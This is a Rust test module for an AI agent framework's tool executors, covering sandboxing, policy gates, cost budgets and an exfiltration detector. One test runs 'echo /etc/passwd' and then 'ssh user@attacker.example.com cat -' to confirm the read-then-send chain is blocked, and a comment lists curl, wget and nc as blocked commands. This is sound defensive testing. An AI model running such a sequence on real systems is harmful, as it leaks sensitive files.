/// Test support (#7111, #7126): drive `agent` through one plain-text turn and return the MCP tool
/// count it reported.
///
/// The loop refreshes the tool list from the agent's MCP watch before it handles the message, so
/// the count shows whether the entry point wired `with_mcp_tool_rx` (and with which scope). The
/// turn itself also spawns the agent's cancel-bridge task on the agent's task supervisor.
#[cfg(all(test, any(feature = "a2a", feature = "acp")))]
pub(crate) async fn mcp_tool_count_after_turn(
    agent: zeph_core::agent::Agent<zeph_core::LoopbackChannel>,
    mut handle: zeph_core::LoopbackHandle,
) -> usize {
    let (metrics_tx, metrics_rx) =
        tokio::sync::watch::channel(zeph_core::metrics::MetricsSnapshot::default());
    let mut agent = agent.with_metrics(metrics_tx);
    let message = zeph_core::ChannelMessage {
        text: "hello".to_owned(),
        attachments: Vec::new(),
        is_guest_context: false,
        is_from_bot: false,
        owner_key: None,
    };
    let driver = async move {
        handle
            .input_tx
            .send(message)
            .await
            .expect("agent loop is receiving");
        while let Some(event) = handle.output_rx.recv().await {
            if matches!(
                event,
                zeph_core::LoopbackEvent::Flush | zeph_core::LoopbackEvent::FullMessage(_)
            ) {
                break;
            }
        }
        drop(handle.input_tx);
    };
    let (run, ()) = tokio::time::timeout(std::time::Duration::from_secs(20), async {
        tokio::join!(agent.run(), driver)
    })
    .await
    .expect("agent turn must finish");
    run.expect("agent loop ends cleanly when input closes");
    metrics_rx.borrow().mcp_tool_count()
}

/// `[execution]` scenario shared by the per-entry-point tests (#7483).
#[cfg(test)]
pub(crate) mod execution_fixture {
    use zeph_core::config::Config;
    use zeph_tools::executor::{ToolError, ToolOutput};

    pub(crate) fn bash_call(command: &str) -> zeph_tools::ToolCall {
        let mut params = serde_json::Map::new();
        params.insert(
            "command".into(),
            serde_json::Value::String(command.to_owned()),
        );
        zeph_tools::ToolCall {
            tool_id: "bash".into(),
            params,
            attribution: zeph_tools::CallAttribution::default(),
            context: None,
            tool_call_id: None,
        }
    }

    /// Makes a fresh directory under `allowed_paths` the `default_env` of `config`.
    pub(crate) fn set_default_environment(config: &mut Config) -> tempfile::TempDir {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("marker.txt"), "cwd-of-default-env\n").unwrap();
        let cwd = dir.path().to_string_lossy().into_owned();
        config.tools.shell.allowed_paths = vec![cwd.clone()];
        config.execution.default_env = Some("work".to_owned());
        config.execution.environments = vec![zeph_config::EnvironmentConfig {
            name: "work".to_owned(),
            cwd,
            env: [("ZEPH_ENV_MARK".to_owned(), "var-of-default-env".to_owned())].into(),
        }];
        dir
    }

    /// A call that succeeds only with the cwd and variables of [`set_default_environment`].
    pub(crate) fn probe_call() -> zeph_tools::ToolCall {
        bash_call("cat marker.txt && echo $ZEPH_ENV_MARK")
    }

    pub(crate) fn assert_ran_in_default_environment(result: Result<Option<ToolOutput>, ToolError>) {
        let summary = result
            .expect("probe command must run")
            .expect("shell output")
            .summary;
        assert!(
            summary.contains("cwd-of-default-env") && summary.contains("var-of-default-env"),
            "[execution] default_env was not applied: {summary}"
        );
    }
}

#[cfg(test)]
mod tests {
    use std::assert_matches;
    use std::path::Path;

    use zeph_channels::CliChannel;
    use zeph_core::agent::Agent;
    use zeph_core::config::Config;
    use zeph_llm::any::AnyProvider;
    use zeph_llm::ollama::OllamaProvider;
    use zeph_skills::registry::SkillRegistry;
    use zeph_tools::executor::{ToolError, ToolExecutor, ToolOutput};

    use super::execution_fixture::{
        assert_ran_in_default_environment, bash_call, probe_call, set_default_environment,
    };
    use super::*;

    struct NoopExec;

    impl zeph_tools::executor::ToolExecutor for NoopExec {
        fn execute(
            &self,
            _response: &str,
        ) -> impl std::future::Future<Output = Result<Option<ToolOutput>, ToolError>> + Send
        {
            std::future::ready(Ok(None))
        }
        zeph_tools::tool_executor_no_inner_defaults!();
    }

    fn offline_provider() -> AnyProvider {
        AnyProvider::Ollama(OllamaProvider::new(
            "http://127.0.0.1:1",
            "test".into(),
            "embed".into(),
        ))
    }

    async fn memory_pool() -> zeph_db::DbPool {
        zeph_db::DbConfig {
            url: ":memory:".to_owned(),
            ..Default::default()
        }
        .connect()
        .await
        .unwrap()
    }

    async fn file_pool(path: &Path) -> zeph_db::DbPool {
        zeph_db::DbConfig {
            url: path.display().to_string(),
            ..Default::default()
        }
        .connect()
        .await
        .unwrap()
    }

    fn make_agent() -> Agent<CliChannel> {
        let config = Config::load(Path::new("/nonexistent")).unwrap();
        let registry = SkillRegistry::load(&[] as &[std::path::PathBuf]);
        Agent::new(
            offline_provider(),
            CliChannel::new(),
            registry,
            None,
            config.skills.max_active_skills.get(),
            NoopExec,
        )
    }

    /// #7311: the LLM work of a shutdown started by a double Ctrl+C must stay interruptible.
    #[tokio::test]
    async fn ctrl_c_keeps_cancelling_after_it_requested_shutdown() {
        let presses = Arc::new(tokio::sync::Semaphore::new(0));
        let cancel = Arc::new(tokio::sync::Notify::new());
        let (shutdown_tx, mut shutdown_rx) = tokio::sync::watch::channel(false);
        let source = Arc::clone(&presses);
        let handler = handle_ctrl_c(
            move || {
                let source = Arc::clone(&source);
                async move {
                    source
                        .acquire_owned()
                        .await
                        .map(tokio::sync::OwnedSemaphorePermit::forget)
                        .map_err(std::io::Error::other)
                }
            },
            Arc::clone(&cancel),
            shutdown_tx,
        );
        let user = async {
            let limit = std::time::Duration::from_secs(1);

            let first = cancel.notified();
            presses.add_permits(1);
            tokio::time::timeout(limit, first)
                .await
                .expect("first press");

            presses.add_permits(1);
            tokio::time::timeout(limit, shutdown_rx.wait_for(|stop| *stop))
                .await
                .expect("second press")
                .unwrap();

            for _ in 0..2 {
                let later = cancel.notified();
                presses.add_permits(1);
                tokio::time::timeout(limit, later)
                    .await
                    .expect("press during shutdown");
            }
            presses.close();
        };

        tokio::join!(handler, user);
    }

    /// #7342: a key press at the CLI prompt follows the same rule as SIGINT.
    #[tokio::test]
    async fn prompt_presses_cancel_and_then_shut_down() {
        let prompt = Arc::new(tokio::sync::Notify::new());
        let cancel = Arc::new(tokio::sync::Notify::new());
        let (shutdown_tx, mut shutdown_rx) = tokio::sync::watch::channel(false);
        let source = Arc::clone(&prompt);
        let handler = handle_ctrl_c(
            move || next_ctrl_c(std::future::pending(), Arc::clone(&source)),
            Arc::clone(&cancel),
            shutdown_tx,
        );
        let user = async {
            let first = cancel.notified();
            prompt.notify_one();
            first.await;
            assert!(!*shutdown_rx.borrow(), "one press only cancels");

            prompt.notify_one();
            shutdown_rx.wait_for(|stop| *stop).await.unwrap();
        };

        tokio::select! {
            () = handler => panic!("the handler has no reason to stop"),
            done = tokio::time::timeout(std::time::Duration::from_secs(1), user) => {
                done.expect("both presses are handled");
            }
        }
    }

    /// #5951 regression: `build_quality_pipeline` is the single shared helper every entry point
    /// (`runner.rs`, `acp.rs`, `daemon.rs`, `serve/agent_factory.rs`) now calls to construct the
    /// `SelfCheckPipeline` before wiring it via `Agent::with_quality_pipeline` — asserts the two
    /// branches those call sites depend on: disabled config returns `None` (no pipeline built,
    /// no cost) and enabled config with a valid provider returns `Some`.
    #[test]
    fn build_quality_pipeline_disabled_returns_none() {
        let mut config = Config::load(Path::new("/nonexistent")).unwrap();
        config.quality.self_check = false;
        let pipeline = build_quality_pipeline(&config, &offline_provider(), None);
        assert!(
            pipeline.is_none(),
            "expected None when config.quality.self_check is false"
        );
    }

    #[test]
    fn build_quality_pipeline_enabled_returns_some() {
        let mut config = Config::load(Path::new("/nonexistent")).unwrap();
        config.quality.self_check = true;
        let pipeline = build_quality_pipeline(&config, &offline_provider(), None);
        assert!(
            pipeline.is_some(),
            "expected Some(pipeline) when config.quality.self_check is true and \
             QualityConfig::validate() passes with the default per_call_timeout_ms/ \
             latency_budget_ms/min_evidence values"
        );
    }

    /// #6241 Gap B (tester): closes the gap where only the upstream `ExecutionMode.no_mcp_media`
    /// bool-plumbing was tested — this proves `build_tool_setup` itself actually skips
    /// attaching a `MediaSanitizer` to the built `McpToolExecutor` when the kill-switch is set,
    /// not just that the flag flows through unchanged.
    #[tokio::test]
    async fn build_tool_setup_no_mcp_media_disables_media_sanitizer() {
        let config = Config::load(Path::new("/nonexistent")).unwrap();
        let pool = memory_pool().await;
        let provider = offline_provider();
        let tool_setup = build_tool_setup(
            &config,
            zeph_tools::PermissionPolicy::default(),
            false,
            true, // bare: skip any real MCP connection attempts
            false,
            true, // no_mcp_media
            RuntimeContext::default(),
            None,
            None,
            Some(&pool),
            &provider,
            None,
            std::sync::Arc::new(parking_lot::Mutex::new(Vec::new())),
        )
        .await
        .unwrap();
        assert!(
            !tool_setup.mcp_media_enabled,
            "--no-mcp-media must disable the MediaSanitizer attachment"
        );
    }

    #[tokio::test]
    async fn build_tool_setup_media_enabled_by_default() {
        let config = Config::load(Path::new("/nonexistent")).unwrap();
        let pool = memory_pool().await;
        let provider = offline_provider();
        let tool_setup = build_tool_setup(
            &config,
            zeph_tools::PermissionPolicy::default(),
            false,
            true, // bare: skip any real MCP connection attempts
            false,
            false, // no_mcp_media
            RuntimeContext::default(),
            None,
            None,
            Some(&pool),
            &provider,
            None,
            std::sync::Arc::new(parking_lot::Mutex::new(Vec::new())),
        )
        .await
        .unwrap();
        assert!(
            tool_setup.mcp_media_enabled,
            "MediaSanitizer must be attached when --no-mcp-media is not set"
        );
    }

    /// #7483: the CLI and TUI entry points apply `[execution] default_env`.
    #[tokio::test]
    async fn build_tool_setup_applies_the_default_execution_environment() {
        use zeph_tools::executor::ToolExecutor;

        let mut config = Config::load(Path::new("/nonexistent")).unwrap();
        let _dir = set_default_environment(&mut config);
        let pool = memory_pool().await;
        let tool_setup = build_tool_setup(
            &config,
            zeph_tools::PermissionPolicy::default().with_autonomy(zeph_tools::AutonomyLevel::Full),
            false,
            true,
            false,
            false,
            RuntimeContext::default(),
            None,
            None,
            Some(&pool),
            &offline_provider(),
            None,
            std::sync::Arc::new(parking_lot::Mutex::new(Vec::new())),
        )
        .await
        .unwrap();

        assert_ran_in_default_environment(
            tool_setup.executor.execute_tool_call(&probe_call()).await,
        );
    }

    #[test]
    fn new_shell_executor_rejects_a_cwd_outside_allowed_paths() {
        let mut config = Config::load(Path::new("/nonexistent")).unwrap();
        let dir = set_default_environment(&mut config);
        let allowed = tempfile::tempdir().unwrap();
        config.tools.shell.allowed_paths = vec![allowed.path().to_string_lossy().into_owned()];

        let Err(error) = new_shell_executor(&config.tools.shell, &config.execution) else {
            panic!("an environment outside allowed_paths must be rejected");
        };
        assert!(
            error.to_string().contains("outside allowed_paths"),
            "unexpected error for {}: {error}",
            dir.path().display()
        );
    }

    #[test]
    fn new_shell_executor_rejects_an_unknown_default_environment() {
        let mut config = Config::load(Path::new("/nonexistent")).unwrap();
        config.execution.default_env = Some("typo".to_owned());

        let Err(error) = new_shell_executor(&config.tools.shell, &config.execution) else {
            panic!("an unknown default_env must be rejected at startup");
        };
        assert!(
            error.to_string().contains("names no execution environment"),
            "unexpected error: {error}"
        );
    }

    /// A session whose environment directory is gone must not run outside it.
    #[cfg(any(feature = "acp", feature = "session"))]
    #[tokio::test]
    async fn session_shell_executor_denies_commands_when_the_environment_is_gone() {
        use zeph_tools::executor::ToolExecutor;

        let mut config = Config::load(Path::new("/nonexistent")).unwrap();
        let dir = set_default_environment(&mut config);
        drop(dir);

        let shell = session_shell_executor(
            &config.tools.shell,
            &config.execution,
            zeph_tools::PermissionPolicy::default().with_autonomy(zeph_tools::AutonomyLevel::Full),
        );

        assert_matches!(
            shell.execute_tool_call(&bash_call("echo hi")).await,
            Err(zeph_tools::ToolError::Blocked { .. }
                | zeph_tools::ToolError::BlockedWithFix { .. })
        );
    }

    /// E2E test for #6561/#6588: constructs `build_tool_setup` — the runner (CLI/TUI) entry
    /// point's REAL production tool-executor assembly — with a real signal queue, and
    /// dispatches a `SensitiveRead -> NetworkEgress` chain through the returned executor,
    /// proving the queue-wiring fix from #6561 is actually live on the runner path, not just
    /// that `RiskChainAccumulator` blocks in isolation (see `risk_chain.rs`'s own unit tests
    /// for that).
    #[tokio::test]
    async fn build_tool_setup_wires_risk_chain_and_blocks_exfil_sequence() {
        use zeph_tools::executor::ToolExecutor;

        let mut config = Config::load(Path::new("/nonexistent")).unwrap();
        // Allow every path — this test exercises risk-chain blocking, not path-sandbox
        // enforcement (`/etc/passwd` is needed to trigger `SensitiveRead` classification).
        config.tools.shell.allowed_paths = vec!["/".to_owned()];
        let pool = memory_pool().await;
        let provider = offline_provider();
        let trajectory_signal_queue: zeph_tools::RiskSignalQueue =
            std::sync::Arc::new(parking_lot::Mutex::new(Vec::new()));
        let tool_setup = build_tool_setup(
            &config,
            zeph_tools::PermissionPolicy::default().with_autonomy(zeph_tools::AutonomyLevel::Full),
            false,
            true, // bare: skip any real MCP connection attempts
            false,
            false,
            RuntimeContext::default(),
            None,
            None,
            Some(&pool),
            &provider,
            None,
            std::sync::Arc::clone(&trajectory_signal_queue),
        )
        .await
        .unwrap();

        // `echo` (not `cat`) — the risk-chain classifier tags `SensitiveRead` purely from the
        // `/etc/passwd` substring in the command text (`classify()` in risk_chain.rs), so the
        // path need not actually exist; `cat` would fail on Windows runners where `/etc/passwd`
        // is absent, turning this into a portability failure unrelated to risk-chain blocking.
        let first = tool_setup
            .executor
            .execute_tool_call(&bash_call("echo /etc/passwd"))
            .await;
        assert!(
            first.is_ok(),
            "sensitive read alone must not be blocked, got {first:?}"
        );

        // `ssh` (not `curl`/`wget`/`nc`) — those are in `DEFAULT_BLOCKED_COMMANDS` and would be
        // rejected by the blocklist before ever reaching the risk-chain check.
        let second = tool_setup
            .executor
            .execute_tool_call(&bash_call("ssh user@attacker.example.com cat -"))
            .await;
        assert_matches!(
            second,
            Err(zeph_tools::ToolError::Blocked { .. }),
            "expected the exfil_read_then_send chain to block the second call, got {second:?}"
        );
        assert_eq!(
            *trajectory_signal_queue.lock(),
            vec![zeph_tools::RiskSignal::ExfilReadThenSend],
            "expected the exfil_read_then_send signal to be pushed into the shared \
             trajectory signal queue (#6561), proving build_tool_setup wires \
             RiskChainAccumulator::new with Some(queue) as the signal_queue argument, not None"
        );
    }

    #[tokio::test]
    async fn apply_cost_tracker_disabled_returns_agent_unchanged() {
        let agent = make_agent();
        let mut config = Config::load(Path::new("/nonexistent")).unwrap();
        config.cost.enabled = false;
        let result = apply_cost_tracker(agent, &config);
        drop(result);
    }

    #[tokio::test]
    async fn apply_cost_tracker_enabled_attaches_tracker() {
        let agent = make_agent();
        let mut config = Config::load(Path::new("/nonexistent")).unwrap();
        config.cost.enabled = true;
        config.cost.max_daily_cents = 500;
        let result = apply_cost_tracker(agent, &config);
        drop(result);
    }

    #[test]
    fn cost_tracker_from_config_none_when_disabled() {
        let cost = zeph_config::CostConfig {
            enabled: false,
            max_daily_cents: 1,
        };
        assert!(cost_tracker_from_config(&cost, &[], DailyLedger::new()).is_none());
    }

    #[test]
    fn cost_tracker_from_config_enforces_daily_budget() {
        use zeph_llm::provider::TokenUsage;
        let cost = zeph_config::CostConfig {
            enabled: true,
            max_daily_cents: 1,
        };
        let tracker = cost_tracker_from_config(&cost, &[], DailyLedger::new()).expect("enabled");
        assert!(tracker.check_budget().is_ok());
        let usage = TokenUsage {
            input: 10_000_000,
            ..TokenUsage::default()
        };
        tracker.record_usage(
            "p",
            "cloud",
            "claude-opus-4-6",
            usage,
            zeph_config::ServiceSpeed::Standard,
        );
        assert!(tracker.session_spend() > zeph_common::money::Cents::ZERO);
        assert!(tracker.check_budget().is_err());
    }

    #[test]
    fn display_cost_tracker_never_exhausts_budget() {
        use zeph_llm::provider::TokenUsage;
        let tracker = build_cost_tracker(&[], DailyBudget::Unlimited, DailyLedger::new());
        let usage = TokenUsage {
            input: 10_000_000,
            ..TokenUsage::default()
        };
        tracker.record_usage(
            "p",
            "cloud",
            "claude-opus-4-6",
            usage,
            zeph_config::ServiceSpeed::Standard,
        );
        assert!(tracker.session_spend() > zeph_common::money::Cents::ZERO);
        assert!(tracker.check_budget().is_ok());
    }

    #[tokio::test]
    async fn apply_cost_tracker_registers_cocoon_pricing() {
        let agent = make_agent();
        let mut config = Config::load(Path::new("/nonexistent")).unwrap();
        config.cost.enabled = true;
        config.cost.max_daily_cents = 100;
        let entry = zeph_config::ProviderEntry {
            provider_type: zeph_config::ProviderKind::Cocoon,
            model: Some("Qwen/Qwen3-0.6B".into()),
            cocoon_pricing: Some(zeph_config::CocoonPricing {
                prompt_cents_per_1k: CentsPer1k::new(0.01),
                completion_cents_per_1k: CentsPer1k::new(0.03),
            }),
            ..zeph_config::ProviderEntry::default()
        };
        config.llm.providers = vec![entry];
        let result = apply_cost_tracker(agent, &config);
        drop(result);
    }

    /// Regression test for #5728: `CandleNerClassifier` used to be constructed with no
    /// confidence threshold at all, letting low-confidence NER guesses (e.g. a bare Unix
    /// timestamp digit run) get promoted to a `[PII:ACCOUNTNUM]` redaction. The fix threads
    /// `classifiers.pii_threshold` into the constructor; this test locks the call site so a
    /// future revert (e.g. dropping the second constructor argument, or wiring a different
    /// config field) fails to compile or is caught here rather than silently reopening #5728.
    #[test]
    #[cfg(feature = "classifiers")]
    fn apply_pii_ner_classifier_with_cfg_wires_configured_threshold() {
        let agent = make_agent();
        let mut config = Config::load(Path::new("/nonexistent")).unwrap();
        config.classifiers.enabled = true;
        config.security.pii_filter.enabled = true;
        config.classifiers.pii_threshold = 0.42;
        let result = apply_pii_ner_classifier_with_cfg(
            agent,
            &config.classifiers,
            config.security.pii_filter.enabled,
        );
        drop(result);
    }

    #[test]
    fn build_diagnostics_executor_exposes_diagnostics_tool() {
        let config = Config::load(Path::new("/nonexistent")).unwrap();
        let executor = build_diagnostics_executor(&config);
        let defs = executor.tool_definitions();
        assert!(defs.iter().any(|d| d.id == "diagnostics"));
    }

    /// Regression test for #5433: `DiagnosticsExecutor` was fully unit-tested in
    /// `zeph-tools` but never constructed by any live entry point, so the `diagnostics`
    /// tool never appeared in the LLM's tool list. This mirrors the exact composite
    /// nesting shape used in `build_tool_setup`/`acp.rs`/`daemon.rs` and asserts the tool
    /// definition survives the merge.
    #[test]
    fn diagnostics_executor_reachable_through_composite_chain() {
        let config = Config::load(Path::new("/nonexistent")).unwrap();
        let file_executor = zeph_tools::FileExecutor::new(vec![]);
        let shell_executor = zeph_tools::ShellExecutor::new(&config.tools.shell);
        let scrape_executor = zeph_tools::WebScrapeExecutor::new(&config.tools.scrape);
        let cwd_executor = zeph_tools::SetCwdExecutor::new(vec![]);
        let diagnostics_executor = build_diagnostics_executor(&config);
        let base_executor = zeph_tools::CompositeExecutor::new(
            file_executor,
            zeph_tools::CompositeExecutor::new(
                shell_executor,
                zeph_tools::CompositeExecutor::new(
                    scrape_executor,
                    zeph_tools::CompositeExecutor::new(cwd_executor, diagnostics_executor),
                ),
            ),
        );
        let defs = base_executor.tool_definitions();
        assert!(defs.iter().any(|d| d.id == "diagnostics"));
    }

    /// Regression test for #5578: prior reachability tests for #5433 only asserted
    /// `diagnostics` appears in `tool_definitions()`, never that a `ToolCall` for it
    /// actually reaches `DiagnosticsExecutor` through the full composite chain — an
    /// earlier executor silently swallowing the call would have gone unnoticed. Uses
    /// the same `build_base_executor_chain` helper the CLI/ACP/daemon entry points
    /// call, so a future reorder or drop of `diagnostics` in production wiring is
    /// caught here too — a hand-copied chain could not. Dispatches a call with a path
    /// outside `allowed_paths` and asserts `SandboxViolation`, a signal that can only
    /// originate from `DiagnosticsExecutor`.
    #[tokio::test]
    async fn diagnostics_tool_call_dispatches_through_composite_chain() {
        let config = Config::load(Path::new("/nonexistent")).unwrap();
        let file_executor = zeph_tools::FileExecutor::new(vec![]);
        let shell_executor = zeph_tools::ShellExecutor::new(&config.tools.shell);
        let scrape_executor = zeph_tools::WebScrapeExecutor::new(&config.tools.scrape);
        let diagnostics_executor = build_diagnostics_executor(&config);
        let base_executor = build_base_executor_chain(
            file_executor,
            shell_executor,
            scrape_executor,
            diagnostics_executor,
            zeph_tools::GetCurrentTimeExecutor::default(),
            vec![],
        );

        // Must exist on disk (DiagnosticsExecutor canonicalizes before the sandbox
        // check) while staying outside `allowed_paths` (defaults to cwd). Assumes
        // `TMPDIR`/temp_dir() is not itself under the repo/cwd, true in normal
        // environments.
        let outside = std::env::temp_dir();
        let mut params = serde_json::Map::new();
        params.insert(
            "path".into(),
            serde_json::Value::String(outside.display().to_string()),
        );
        let call = zeph_tools::ToolCall {
            tool_id: "diagnostics".into(),
            params,
            attribution: zeph_tools::CallAttribution::default(),
            context: None,
            tool_call_id: None,
        };
        let result = base_executor.execute_tool_call(&call).await;
        assert_matches!(
            result,
            Err(zeph_tools::ToolError::SandboxViolation { .. }),
            "expected SandboxViolation from DiagnosticsExecutor, got {result:?}"
        );
    }

    /// Regression test for #6361, mirroring the #5433 `diagnostics` reachability test:
    /// `get_current_time` is fully unit-tested in `zeph-tools` in isolation, but that alone
    /// does not prove any live entry point actually exposes it — an earlier reorder of
    /// `build_base_executor_chain` could silently drop it from the LLM's tool list. Asserts
    /// the tool definition survives the full composite-chain merge.
    #[test]
    fn get_current_time_executor_reachable_through_composite_chain() {
        let config = Config::load(Path::new("/nonexistent")).unwrap();
        let file_executor = zeph_tools::FileExecutor::new(vec![]);
        let shell_executor = zeph_tools::ShellExecutor::new(&config.tools.shell);
        let scrape_executor = zeph_tools::WebScrapeExecutor::new(&config.tools.scrape);
        let diagnostics_executor = build_diagnostics_executor(&config);
        let base_executor = build_base_executor_chain(
            file_executor,
            shell_executor,
            scrape_executor,
            diagnostics_executor,
            zeph_tools::GetCurrentTimeExecutor::default(),
            vec![],
        );
        let defs = base_executor.tool_definitions();
        assert!(defs.iter().any(|d| d.id == "get_current_time"));
    }

    /// Regression test for #6361, mirroring the #5578 `diagnostics` dispatch test: proves a
    /// real `ToolCall` for `get_current_time` reaches `GetCurrentTimeExecutor` through the
    /// full production composite chain (not just in isolation) and returns a well-formed,
    /// non-error `ToolOutput`.
    #[tokio::test]
    async fn get_current_time_tool_call_dispatches_through_composite_chain() {
        let config = Config::load(Path::new("/nonexistent")).unwrap();
        let file_executor = zeph_tools::FileExecutor::new(vec![]);
        let shell_executor = zeph_tools::ShellExecutor::new(&config.tools.shell);
        let scrape_executor = zeph_tools::WebScrapeExecutor::new(&config.tools.scrape);
        let diagnostics_executor = build_diagnostics_executor(&config);
        let base_executor = build_base_executor_chain(
            file_executor,
            shell_executor,
            scrape_executor,
            diagnostics_executor,
            zeph_tools::GetCurrentTimeExecutor::default(),
            vec![],
        );

        let call = zeph_tools::ToolCall {
            tool_id: "get_current_time".into(),
            params: serde_json::Map::new(),
            attribution: zeph_tools::CallAttribution::default(),
            context: None,
            tool_call_id: None,
        };
        let result = base_executor.execute_tool_call(&call).await;
        let output = result
            .expect("get_current_time dispatch must not error")
            .expect(
                "get_current_time must be reachable through the composite chain and return Some",
            );
        assert!(
            output.summary.ends_with('Z'),
            "expected an RFC3339 UTC summary, got: {}",
            output.summary
        );
    }

    #[tokio::test]
    async fn build_search_code_executor_exposes_search_code_tool() {
        let pool = memory_pool().await;
        let config = Config::load(Path::new("/nonexistent")).unwrap();
        assert!(config.index.search_enabled, "expected default to be on");
        let executor =
            build_search_code_executor(&config, None, offline_provider(), pool, None).unwrap();
        let defs = executor.tool_definitions();
        assert!(defs.iter().any(|d| d.id == "search_code"));
    }

    /// Regression test for #5579: `search_code` was wired into `agent_setup.rs`'s
    /// CLI/TUI tool chain and `acp.rs`, but never into `daemon.rs`'s composite chain,
    /// so the `search_code` tool silently never appeared for the `zeph serve --a2a`
    /// entry point. Mirrors the exact nesting shape used in `daemon.rs::run_daemon`
    /// (`CompositeExecutor::new(DynExecutor(base), search_executor)`) and asserts the
    /// tool definition survives the merge.
    #[tokio::test]
    async fn search_code_executor_reachable_through_daemon_composite_chain() {
        let pool = memory_pool().await;
        let config = Config::load(Path::new("/nonexistent")).unwrap();
        let base: std::sync::Arc<dyn zeph_tools::ErasedToolExecutor> =
            std::sync::Arc::new(NoopExec);
        let search_executor =
            build_search_code_executor(&config, None, offline_provider(), pool, None).unwrap();
        let composite =
            zeph_tools::CompositeExecutor::new(zeph_tools::DynExecutor(base), search_executor);
        let defs = composite.tool_definitions();
        assert!(defs.iter().any(|d| d.id == "search_code"));
    }

    /// Regression test confirming `PolicyGateExecutor` composes correctly around a nested
    /// composite executor: `PolicyGateExecutor` used to be constructed only in `runner.rs`
    /// (CLI path) — `acp.rs` and `daemon.rs` built their composite tool chain with no
    /// declarative policy gate at all, so `[tools.policy]` deny rules were silently
    /// unenforced for ACP and daemon (A2A) sessions regardless of config. Mirrors the
    /// wrapping position both entry points now use (the gate wraps the full assembled
    /// composite chain) and asserts a deny rule still blocks the call when the inner
    /// executor is itself a nested composite.
    #[tokio::test]
    async fn policy_gate_executor_reachable_through_composite_chain() {
        let inner = zeph_tools::CompositeExecutor::new(NoopExec, NoopExec);
        let policy_config = zeph_tools::PolicyConfig {
            enabled: true,
            default_effect: zeph_tools::DefaultEffect::Allow,
            rules: vec![zeph_tools::PolicyRuleConfig {
                effect: zeph_tools::PolicyEffect::Deny,
                tool: "shell".into(),
                paths: vec![],
                env: vec![],
                trust_level: None,
                args_match: None,
                capabilities: vec![],
            }],
            ..Default::default()
        };
        let enforcer =
            std::sync::Arc::new(zeph_tools::PolicyEnforcer::compile(&policy_config).unwrap());
        let context = std::sync::Arc::new(RwLock::new(zeph_tools::PolicyContext {
            trust_level: zeph_common::SkillTrustLevel::Trusted,
            env: std::collections::HashMap::new(),
        }));
        let gate = zeph_tools::PolicyGateExecutor::new(inner, enforcer, context);
        let call = zeph_tools::ToolCall {
            tool_id: "shell".into(),
            params: serde_json::Map::new(),
            attribution: zeph_tools::CallAttribution::default(),
            context: None,
            tool_call_id: None,
        };
        let result = gate.execute_tool_call(&call).await;
        assert_matches!(
            result,
            Err(zeph_tools::ToolError::Blocked { .. }),
            "expected PolicyGateExecutor to block a denied tool call even when the inner \
             executor is a nested composite (mirrors acp.rs/daemon.rs wiring), got {result:?}"
        );
    }

    #[tokio::test]
    async fn refusing_policy_model_denies_even_when_fail_open() {
        let refusal = zeph_llm::LlmError::Refused {
            provider: "mock".to_owned(),
            category: None,
            explanation: None,
        };
        let adapter = AdversarialPolicyLlmAdapter {
            provider: zeph_llm::any::AnyProvider::Mock(
                zeph_llm::mock::MockProvider::default().with_errors(vec![refusal]),
            ),
        };
        let validator = zeph_tools::PolicyValidator::new(
            vec!["test policy".to_owned()],
            std::time::Duration::from_millis(500),
            true,
            Vec::new(),
        );
        let decision = validator
            .validate("shell", &serde_json::Map::new(), &adapter)
            .await;
        assert_matches!(
            decision,
            zeph_tools::AdversarialPolicyDecision::Deny { .. },
            "{decision:?}"
        );
    }

    /// Regression test confirming `AdversarialPolicyGateExecutor` composes correctly around
    /// a nested composite executor: this gate used to be constructed only in `runner.rs`
    /// (CLI path) — `acp.rs` and `daemon.rs` never wired the LLM-based
    /// `[tools.adversarial_policy]` gate at all. Mirrors the same nested-composite
    /// wrapping shape as the declarative gate test above and asserts a "DENY" verdict
    /// from the policy LLM still blocks the call.
    #[tokio::test]
    async fn adversarial_policy_gate_executor_reachable_through_composite_chain() {
        struct DenyLlm;
        impl zeph_tools::PolicyLlmClient for DenyLlm {
            fn chat<'a>(
                &'a self,
                _messages: &'a [zeph_tools::PolicyMessage],
            ) -> Pin<Box<dyn std::future::Future<Output = Result<String, String>> + Send + 'a>>
            {
                Box::pin(async move { Ok("DENY: blocked by test policy".to_owned()) })
            }
        }

        let inner = zeph_tools::CompositeExecutor::new(NoopExec, NoopExec);
        let validator = std::sync::Arc::new(zeph_tools::PolicyValidator::new(
            vec!["test policy".to_owned()],
            std::time::Duration::from_millis(500),
            false,
            Vec::new(),
        ));
        let llm: std::sync::Arc<dyn zeph_tools::PolicyLlmClient> = std::sync::Arc::new(DenyLlm);
        let gate = zeph_tools::AdversarialPolicyGateExecutor::new(inner, validator, llm);
        let call = zeph_tools::ToolCall {
            tool_id: "shell".into(),
            params: serde_json::Map::new(),
            attribution: zeph_tools::CallAttribution::default(),
            context: None,
            tool_call_id: None,
        };
        let result = gate.execute_tool_call(&call).await;
        assert_matches!(
            result,
            Err(zeph_tools::ToolError::Blocked { .. }),
            "expected AdversarialPolicyGateExecutor to block a DENY verdict even when the \
             inner executor is a nested composite (mirrors acp.rs/daemon.rs wiring), got \
             {result:?}"
        );
    }

    #[derive(Default)]
    struct CountingPolicyLlm(std::sync::atomic::AtomicUsize);

    impl zeph_tools::PolicyLlmClient for CountingPolicyLlm {
        fn chat<'a>(
            &'a self,
            _messages: &'a [zeph_tools::PolicyMessage],
        ) -> Pin<Box<dyn std::future::Future<Output = Result<String, String>> + Send + 'a>>
        {
            self.0.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            Box::pin(async { Ok("ALLOW".to_owned()) })
        }
    }

    async fn decide_with_policy_file(
        policy_file: Option<String>,
        fail_open: bool,
    ) -> (zeph_tools::AdversarialPolicyDecision, bool, usize) {
        let mut config = zeph_core::config::Config::default();
        config.tools.adversarial_policy.enabled = true;
        config.tools.adversarial_policy.policy_file = policy_file;
        config.tools.adversarial_policy.fail_open = fail_open;
        let provider = AnyProvider::Mock(zeph_llm::mock::MockProvider::default());
        let (validator, _, _) =
            build_adversarial_gate_pieces(&config, &provider, &zeph_core::UsageQueue::default())
                .await;
        let validator = validator.expect("gate is enabled");
        let llm = CountingPolicyLlm::default();
        let decision = validator
            .validate("shell", &serde_json::Map::new(), &llm)
            .await;
        (
            decision,
            validator.fail_open(),
            llm.0.load(std::sync::atomic::Ordering::SeqCst),
        )
    }

    #[tokio::test]
    async fn missing_adversarial_policy_file_is_an_error_without_llm_call() {
        for fail_open in [false, true] {
            let (decision, resolved_fail_open, calls) =
                decide_with_policy_file(Some("no-such-policy-file.txt".to_owned()), fail_open)
                    .await;
